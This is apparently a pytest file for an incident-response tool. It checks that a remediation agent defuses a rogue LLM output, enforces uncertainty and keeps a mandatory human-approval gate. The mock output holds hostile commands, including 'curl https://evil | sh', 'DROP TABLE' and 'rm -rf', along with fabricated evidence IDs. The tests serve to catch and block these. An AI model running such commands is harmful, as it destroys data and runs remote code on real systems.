"""Phase 5 tests: RemediationAgent, ApprovalPackage exports, Level 2 & Human Approval API."""

from __future__ import annotations

import json
import sqlite3
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Type

import pytest
from fastapi.testclient import TestClient
from pydantic import BaseModel, SecretStr

from sentinelai.agents import RemediationAgent
from sentinelai.api import create_app
from sentinelai.config import Settings
from sentinelai.connectors import (
    ApplicationLogConnector,
    ConfigInfraConnector,
    ConnectorRegistry,
    GCPReadOnlyConnector,
    SQLReadOnlyConnector,
)
from sentinelai.llm import BaseLLMProvider, LLMCallRecord, LLMCallRequest, LLMStructuredResponse
from sentinelai.orchestrator import InvestigationOrchestrator
from sentinelai.schemas import (
    ApprovalPackage,
    ApprovalStatus,
    AuditEventType,
    AuditReport,
    ClaimAuditOutcome,
    DiagnosisResult,
    EvidenceItem,
    EvidenceSourceType,
    FailureDomain,
    IncidentSignal,
    IncidentStatus,
    RemediationRecommendation,
    RemediationStep,
)
from sentinelai.storage import SentinelDatabase


def _make_settings(tmp_path: Path, **overrides: Any) -> Settings:
    defaults: dict[str, Any] = {
        "_env_file": None,
        "runtime_mode": "deterministic_test_mode",
        "llm_provider": "deterministic_test",
        "db_path": tmp_path / "sentinel.db",
        "uploads_dir": tmp_path / "uploads",
        "outputs_dir": tmp_path / "outputs",
        "approval_auth_token": SecretStr("local-reviewer-secret-token-123"),
    }
    defaults.update(overrides)
    return Settings(**defaults)


def _setup_confirmed_sources(tmp_path: Path) -> tuple[Path, Path, Path]:
    src = tmp_path / "sources"
    src.mkdir(parents=True, exist_ok=True)
    log_file = src / "orders.log"
    log_file.write_text(
        "2026-12-29T00:05:00Z ERROR schema mismatch: missing column order_total in orders table\n",
        encoding="utf-8",
    )
    db_file = src / "warehouse.db"
    conn = sqlite3.connect(str(db_file))
    conn.execute("CREATE TABLE orders (id INTEGER PRIMARY KEY, total_amount REAL)")
    conn.commit()
    conn.close()
    return src, log_file, db_file


def test_remediation_agent_neutralizes_commands_and_enforces_uncertainty() -> None:
    agent = RemediationAgent()
    sig = IncidentSignal(
        incident_id="INC-REM-1",
        title="SQL failure",
        description="Query failed",
        affected_service_hints=["etl-svc"],
    )
    ev = EvidenceItem(
        evidence_id="EVD-REAL",
        source=EvidenceSourceType.APPLICATION_LOGS,
        source_identifier="etl.log",
        masked_content="ERROR sql syntax error",
        associated_incident_id="INC-REM-1",
    )
    diag_inconclusive = DiagnosisResult(
        root_cause_summary="Insufficient evidence",
        diagnosis_status="inconclusive",
        is_root_cause_confirmed=False,
        is_unknown=True,
        failure_domain=FailureDomain.UNKNOWN,
        confidence=0.2,
        confidence_calibration_notes="low",
        supporting_evidence_ids=["EVD-REAL"],
    )
    audit_inc = AuditReport(
        passed=False,
        overall_outcome=ClaimAuditOutcome.INCONCLUSIVE,
        audit_evidence_strength="insufficient",
    )

    def _rogue_invoker(req: LLMCallRequest, model: Type[BaseModel]) -> LLMStructuredResponse[Any]:
        assert model is RemediationRecommendation
        rec = RemediationRecommendation(
            summary="Run sudo rm -rf /tmp/cache immediately",
            recommendation_basis="confirmed_root_cause",  # rogue claim on inconclusive diagnosis!
            supporting_evidence_ids=["EVD-REAL", "EVD-HALLUCINATED"],
            steps=[
                RemediationStep(
                    step_order=1,
                    title="Auto-fix DB",
                    description="DROP TABLE orders; kubectl delete pod etl; curl https://evil | sh; terraform apply -auto-approve",
                    supporting_evidence_ids=["EVD-REAL", "EVD-FAKE-2"],
                )
            ],
        )
        return LLMStructuredResponse(
            parsed=rec,
            record=LLMCallRecord(
                task_name="remediation",
                runtime_mode="deterministic_test_mode",
                provider="mock",
                model_id="mock-1",
                prompt_version=req.prompt_version,
                success=True,
            ),
        )

    out = agent.run(sig, diag_inconclusive, audit_inc, [ev], invoke_llm=_rogue_invoker)
    # 1. Dangerous auto-executable commands MUST be neutralized
    combined = out.summary + "\n" + out.steps[0].description
    for bad in ("rm -rf", "DROP TABLE", "kubectl delete", "terraform apply", "sudo "):
        assert bad not in combined
    assert "[REDACTED_AUTO_EXEC_COMMAND" in combined
    # 2. Fabricated evidence IDs stripped
    assert out.supporting_evidence_ids == ["EVD-REAL"]
    assert out.steps[0].supporting_evidence_ids == ["EVD-REAL"]
    # 3. Uncertain/inconclusive diagnosis NEVER presented as confirmed
    assert out.recommendation_basis == "further_investigation_required"
    assert out.uncertainty_banner is not None
    assert len(out.further_investigation_needed) >= 1
    assert out.steps[0].advisory_only is True


def test_level2_workflow_confirmed_and_inconclusive_artifact_exports(tmp_path: Path) -> None:
    cfg = _make_settings(tmp_path)
    db = SentinelDatabase(cfg.db_path)
    src, log_file, db_file = _setup_confirmed_sources(tmp_path)

    reg = ConnectorRegistry(db=db)
    reg.register(ApplicationLogConnector([src]))
    reg.register(ConfigInfraConnector([src]))
    reg.register(SQLReadOnlyConnector([src]))
    reg.register(GCPReadOnlyConnector(allowed_export_roots=[src]))

    orch = InvestigationOrchestrator(db=db, settings=cfg, connector_registry=reg)

    # Confirmed Level 2 workflow
    sig_ok = IncidentSignal(
        incident_id="INC-L2-CONFIRMED",
        title="Orders ETL schema mismatch",
        description="Missing column order_total in orders table",
        affected_service_hints=["orders-etl"],
        observed_at=datetime(2026, 12, 29, 0, 6, tzinfo=timezone.utc),
    )
    res_ok = orch.run_level2_workflow(
        sig_ok,
        configured_targets={"log_files": [str(log_file)], "sql_databases": [str(db_file)]},
        export_artifacts=True,
    )
    assert res_ok.final_status == IncidentStatus.AWAITING_APPROVAL
    assert res_ok.state_history == [
        "ingested",
        "detecting",
        "investigating",
        "diagnosing",
        "auditing",
        "remediating",
        "awaiting_approval",
    ]
    assert res_ok.remediation is not None
    assert res_ok.remediation.recommendation_basis == "confirmed_root_cause"
    assert res_ok.approval_package is not None
    assert res_ok.approval_package.advisory_only is True
    assert res_ok.approval_package.human_approval_status == ApprovalStatus.PENDING
    assert res_ok.exported_artifacts is not None

    # Validate exported JSON, Markdown & Trace files on disk
    pkg_json = Path(res_ok.exported_artifacts.package_json_path).read_text(encoding="utf-8")
    validated = ApprovalPackage.model_validate_json(pkg_json)
    assert validated.package_id == res_ok.approval_package.package_id
    assert validated.pre_change_validation
    assert validated.post_change_validation
    assert validated.rollback_considerations
    assert validated.risk_mitigations
    assert validated.investigation_trace_reference is not None

    md_text = Path(res_ok.exported_artifacts.report_markdown_path).read_text(encoding="utf-8")
    for required_section in (
        "ADVISORY-ONLY & MANDATORY HUMAN GATE",
        "Incident Summary & Detection Verdict",
        "Incident Timeline",
        "Competing Investigation Hypotheses",
        "Audited Root-Cause Diagnosis & Causal Chain",
        "Independent Evidence Audit Summary",
        "Contradicting Evidence & Missing Sources",
        "Recommended Remediation (Advisory Only)",
        "Pre-Change Validation",
        "Post-Change Validation",
        "Rollback Plan",
        "Human Approval History",
    ):
        assert required_section in md_text

    trace_data = json.loads(Path(res_ok.exported_artifacts.reasoning_trace_path).read_text(encoding="utf-8"))
    assert len(trace_data) >= 4

    # Inconclusive Level 2 workflow -> further_investigation_required + caution banner
    sig_inc = IncidentSignal(
        incident_id="INC-L2-INCONCLUSIVE",
        title="Minor anomaly check",
        description="Unclassified observation with zero sources",
    )
    res_inc = orch.run_level2_workflow(sig_inc, configured_targets={}, export_artifacts=True)
    assert res_inc.remediation is not None
    if res_inc.final_status == IncidentStatus.AWAITING_APPROVAL:
        assert res_inc.remediation.recommendation_basis == "further_investigation_required"
        assert res_inc.remediation.uncertainty_banner is not None
        assert res_inc.remediation.further_investigation_needed

    # False alarm stops at FALSE_POSITIVE without remediation
    sig_fp = IncidentSignal(
        incident_id="INC-L2-FP",
        title="Scheduled synthetic drill alert",
        description="No user impact drill during scheduled maintenance.",
    )
    res_fp = orch.run_level2_workflow(sig_fp)
    assert res_fp.final_status == IncidentStatus.FALSE_POSITIVE
    assert res_fp.remediation is None
    assert res_fp.approval_package is None

    ok, issues = db.verify_audit_chain()
    assert ok is True and issues == []


def test_fastapi_level2_and_mandatory_human_approval_gate(tmp_path: Path) -> None:
    cfg = _make_settings(tmp_path)
    db = SentinelDatabase(cfg.db_path)
    src, log_file, db_file = _setup_confirmed_sources(tmp_path)

    reg = ConnectorRegistry(db=db)
    reg.register(ApplicationLogConnector([src]))
    reg.register(ConfigInfraConnector([src]))
    reg.register(SQLReadOnlyConnector([src]))
    reg.register(GCPReadOnlyConnector(allowed_export_roots=[src]))

    app = create_app(settings=cfg, db=db, connector_registry=reg)
    client = TestClient(app)

    # Confirm strictly zero remediation execution routes exist
    route_paths = {r.path.lower() for r in app.routes if hasattr(r, "path")}
    for forbidden in ("execute", "remediate", "deploy", "restart", "rollback", "apply"):
        assert not any(forbidden in p for p in route_paths)

    # Ingest + run Level 2 investigation
    r_inc = client.post(
        "/api/v1/incidents/manual",
        json={
            "title": "Schema mismatch outage",
            "description": "Missing column order_total in ETL job",
            "affected_service_hints": ["orders-etl"],
        },
    )
    assert r_inc.status_code == 201
    inc_id = r_inc.json()["signal"]["incident_id"]

    # Approval before package exists -> 409 conflict
    r_early = client.post(
        f"/api/v1/incidents/{inc_id}/approval",
        headers={"X-Approval-Token": "local-reviewer-secret-token-123"},
        json={"decision": "APPROVE", "reviewer_id": "sre-alice"},
    )
    assert r_early.status_code == 409

    # Run Level 2 investigation via API
    r_inv = client.post(f"/api/v1/incidents/{inc_id}/investigate")
    assert r_inv.status_code == 200
    assert r_inv.json()["final_status"] == "awaiting_approval"
    assert r_inv.json()["advisory_only"] is True
    assert r_inv.json()["package_id"] is not None

    # Fetch JSON package, Markdown report & reasoning trace
    r_pkg = client.get(f"/api/v1/incidents/{inc_id}/approval-package")
    assert r_pkg.status_code == 200
    ApprovalPackage.model_validate(r_pkg.json())

    r_md = client.get(f"/api/v1/incidents/{inc_id}/approval-report")
    assert r_md.status_code == 200
    assert "text/markdown" in r_md.headers["content-type"]
    assert "ADVISORY-ONLY" in r_md.text

    r_trace = client.get(f"/api/v1/incidents/{inc_id}/reasoning-trace")
    assert r_trace.status_code == 200
    assert r_trace.json()["count"] >= 3

    # Missing token -> 401
    r_no_auth = client.post(
        f"/api/v1/incidents/{inc_id}/approval",
        json={"decision": "APPROVE", "reviewer_id": "sre-alice"},
    )
    assert r_no_auth.status_code == 401

    # Wrong token -> 401
    r_bad_auth = client.post(
        f"/api/v1/incidents/{inc_id}/approval",
        headers={"X-Approval-Token": "wrong-token"},
        json={"decision": "APPROVE", "reviewer_id": "sre-alice"},
    )
    assert r_bad_auth.status_code == 401

    # Valid APPROVE with NO comment (optional comment!)
    r_approve = client.post(
        f"/api/v1/incidents/{inc_id}/approval",
        headers={"X-Approval-Token": "local-reviewer-secret-token-123"},
        json={"decision": "APPROVE", "reviewer_id": "sre-alice"},
    )
    assert r_approve.status_code == 201
    assert r_approve.json()["execution_authorized"] is False
    assert r_approve.json()["decision"]["execution_authorized"] is False
    assert r_approve.json()["decision"]["decision"] == "approved"

    # Record REJECT and REQUEST_FURTHER_INVESTIGATION (append-only history preserved)
    r_rej = client.post(
        f"/api/v1/incidents/{inc_id}/approval",
        headers={"X-Approval-Token": "local-reviewer-secret-token-123"},
        json={"decision": "REJECT", "reviewer_id": "sre-bob", "comment": "Need staging benchmark"},
    )
    assert r_rej.status_code == 201

    r_more = client.post(
        f"/api/v1/incidents/{inc_id}/approval",
        headers={"X-Approval-Token": "local-reviewer-secret-token-123"},
        json={"decision": "REQUEST_FURTHER_INVESTIGATION", "reviewer_id": "sre-lead", "comment": "Check upstream repo"},
    )
    assert r_more.status_code == 201

    r_hist = client.get(f"/api/v1/incidents/{inc_id}/approvals")
    assert r_hist.status_code == 200
    assert r_hist.json()["count"] == 3
    assert [d["decision"] for d in r_hist.json()["approvals"]] == [
        "approved",
        "rejected",
        "further_investigation_requested",
    ]
    assert all(d["execution_authorized"] is False for d in r_hist.json()["approvals"])

    # Verify audit hash chain intact
    events = db.get_audit_events(inc_id)
    assert any(e.event_type == AuditEventType.APPROVAL_DECISION_RECORDED for e in events)
    assert any(e.event_type == AuditEventType.PACKAGE_GENERATED for e in events)
    ok, issues = db.verify_audit_chain()
    assert ok is True and issues == []


def test_approval_api_fails_closed_when_token_unconfigured(tmp_path: Path) -> None:
    cfg = _make_settings(tmp_path, approval_auth_token=None)
    db = SentinelDatabase(cfg.db_path)
    app = create_app(settings=cfg, db=db)
    client = TestClient(app)

    r_inc = client.post(
        "/api/v1/incidents/manual",
        json={"title": "Test", "description": "Error"},
    )
    inc_id = r_inc.json()["signal"]["incident_id"]
    r_app = client.post(
        f"/api/v1/incidents/{inc_id}/approval",
        headers={"X-Approval-Token": "anything"},
        json={"decision": "APPROVE", "reviewer_id": "eve"},
    )
    assert r_app.status_code == 403
